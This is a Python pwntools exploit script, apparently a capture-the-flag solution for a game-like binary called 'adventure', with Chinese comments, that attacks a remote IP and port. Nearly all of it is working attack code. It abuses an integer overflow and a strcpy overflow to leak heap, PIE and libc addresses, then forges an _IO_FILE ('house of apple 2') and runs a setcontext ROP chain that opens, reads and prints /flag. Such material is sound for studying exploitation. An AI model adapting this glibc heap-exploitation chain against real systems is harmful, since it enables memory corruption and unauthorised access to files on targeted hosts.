#!/usr/bin/env python3
# adventure（SAINTSEC 版 exp，整理注释）
from pwn import *
context.log_level = "debug"
context.terminal = ["wt.exe", "wsl"]

p = remote("47.94.213.12", 36865)
libc = ELF("./libc.so.6")

p.sendlineafter(b"Name:", b"warrior")

# --- 1) 整数溢出白嫖：4 号商品 stock*price 溢出 ---
p.sendlineafter(b"> ", b"shop")
p.sendlineafter(b"Choose option: ", b"12")
p.sendlineafter(b"Enter item number to buy :", b"4")
p.sendlineafter(b"How many? (1-8500600):", b"8500600")
p.sendline(b"1")
for item in (b"7", b"10"):
    p.sendlineafter(b"Choose option: ", b"12")
    p.sendlineafter(b"Enter item number to buy :", item)
    p.sendline(b"1")

# --- 2) 屠龙 ---
p.sendlineafter(b"Choose option: ", b"14")
for a in b"ssss":
    p.sendlineafter(b"> ", bytes([a]))
p.sendlineafter(b"> ", b"d")
p.sendlineafter(b"> ", b"search")
p.sendlineafter(b"Choose action: ", b"5")
p.sendlineafter(b"Select item: ", b"1")
p.sendlineafter(b"How many to use? (1-8500600):", b"160000")
p.sendlineafter(b"Select item: ", b"3")

# --- 3) 卖戒指（变 999 个）再买回，构造可复用的 strcpy 溢出 ---
p.sendlineafter(b"> ", b"shop")
p.sendlineafter(b"Choose option: ", b"13")
p.sendlineafter(b"sell", b"2")
p.sendlineafter("(1-1):", b"1")
p.sendlineafter(b"Sell", b"y")
p.sendlineafter(b"Press Enter to continue", b"n")
sleep(0.2)
for item in (b"5", b"1", b"2", b"3"):
    p.sendlineafter(b"Choose option: ", b"13")
    p.sendlineafter(b"Enter item number to buy :", item)
    p.sendlineafter(b"How many", b"1")
    p.sendlineafter(b"Press Enter to continue", b"n")

# --- 4) 泄堆基址 ---
name = b"A" * 0x3f
p.sendlineafter(b"> ", b"inv")
p.sendlineafter(b"Select item : ", b"3")
p.sendlineafter(b"Choose action: ", b"1")
p.sendlineafter(b"Paralysis Ring New name : ", name)
p.recvuntil("Paralysis Ring description : ")
heap_base = u64(p.recv(5).ljust(0x8, b"\x00")) * 0x1000
print(hex(heap_base))
p.sendlineafter("Paralysis Ring New description ", "fuck")

# --- 5) 泄 PIE ---
p.sendlineafter(b"> ", b"shop")
p.sendlineafter(b"Choose option: ", b"13")
p.sendlineafter(b"Enter item number to buy :", b"5")
p.sendlineafter(b"How many", b"1")
p.sendlineafter(b"Press Enter to continue", b"n")
p.sendlineafter(b"Choose option: ", b"15")
p.sendlineafter(b"> ", b"inv")
p.sendlineafter(b"Select item : ", b"3")
p.sendlineafter(b"Choose action: ", b"1")
p.sendlineafter(b"Paralysis Ring New name : ", name + b"A" + p64(0x6c0 + heap_base))
p.recvuntil("Paralysis Ring description : ")
pie = u64(p.recv(6).ljust(0x8, b"\x00")) - 0x1FFBF
print(hex(pie))
p.sendlineafter("Paralysis Ring New description ", "A" * 0x20)

# --- 6) 泄 libc ---
p.sendlineafter(b"> ", b"shop")
p.sendlineafter(b"Choose option: ", b"13")
p.sendlineafter(b"Enter item number to buy :", b"5")
p.sendlineafter(b"How many", b"1")
p.sendlineafter(b"Press Enter to continue", b"n")
p.sendlineafter(b"Choose option: ", b"15")
p.sendlineafter(b"> ", b"inv")
p.sendlineafter(b"Select item : ", b"3")
p.sendlineafter(b"Choose action: ", b"1")
p.sendlineafter(b"Paralysis Ring New name : ", name + b"A" + p64(0x37080 + pie))
p.recvuntil("Paralysis Ring description : ")
libc.address = u64(p.recv(6).ljust(0x8, b"\x00")) - 0x46c370 - 0x1B7000
p.sendlineafter("Paralysis Ring New description ", p64(libc.address + 0x46c370 + 0x1B7000))

# --- 7) 伪造 _IO_FILE（house of apple 2） ---
ret = libc.address + 0x29139
setcontext = libc.sym["setcontext"]
_IO_wfile_jumps = libc.sym["_IO_wfile_jumps"]
FP = heap_base + 0x25d0
A = FP + 0x100
B = A + 0xe0 - 0x60
ROP_addr = heap_base + 0x25d0 + 0x200

payload = (0xa0 - 0x10) * b"\x00" + p64(A)
payload = payload.ljust(0xc8, b"\x00") + p64(_IO_wfile_jumps - 0x40)
payload = payload.ljust(0x190, b"\x00") + p64(ROP_addr) + p64(ret)
payload = payload.ljust(0xf0 + 0xe0, b"\x00") + p64(B) + p64(setcontext + 61)

syscall   = libc.address + 0x91316
pop_rax   = libc.address + 0x45eb0
pop_rdi   = libc.address + 0x2a3e5
pop_rsi   = libc.address + 0x2be51
pop_rdx_rbx = libc.address + 0x904a9

orw  = p64(ret) + p64(ret)
orw += p64(pop_rdi) + p64(heap_base + 0x25d0 + 0x300 - 0x10)
orw += p64(pop_rsi) + p64(0)
orw += p64(pop_rdx_rbx) + p64(0) * 2
orw += p64(pop_rax) + p64(0x2) + p64(syscall)          # open("/flag", 0)
orw += p64(pop_rdi) + p64(3) + p64(pop_rsi) + p64(heap_base + 0x400)
orw += p64(pop_rdx_rbx) + p64(0x40) * 2 + p64(libc.sym["read"])
orw += p64(pop_rdi) + p64(1) + p64(libc.sym["write"])

p.sendlineafter(b"> ", (((b"\x00" * 0x20 + payload).ljust(0x200, b"A") + orw)
                        .ljust(0x300, b"A") + b"/flag\x00").ljust(0x400, b"A"))
p.sendlineafter(">", "exit")
p.interactive()
